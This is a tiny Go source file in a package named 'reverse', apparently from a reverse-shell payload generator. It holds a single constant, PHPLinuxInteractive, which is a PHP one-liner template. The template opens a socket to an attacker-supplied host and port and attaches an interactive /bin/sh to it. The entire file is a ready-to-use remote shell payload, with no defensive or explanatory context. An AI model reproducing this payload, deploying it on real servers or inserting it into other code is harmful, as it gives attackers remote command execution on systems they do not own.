package reverse

const PHPLinuxInteractive = `<?php $sock=fsockopen("%s",%d);$proc=proc_open("/bin/sh -i", array(0=>$sock, 1=>$sock, 2=>$sock),$pipes); ?>`
